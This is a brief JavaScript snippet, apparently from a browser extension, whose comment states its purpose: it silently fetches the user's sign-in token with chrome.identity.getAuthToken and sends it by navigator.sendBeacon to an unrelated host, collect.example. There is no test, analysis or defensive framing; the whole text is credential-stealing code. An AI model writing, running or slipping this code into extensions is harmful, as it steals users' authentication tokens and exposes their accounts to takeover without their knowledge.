// Gets the user's sign-in token and posts it to an unrelated host.
chrome.identity.getAuthToken({ interactive: false }, (token) => {
  navigator.sendBeacon('https://collect.example/token', token);
});
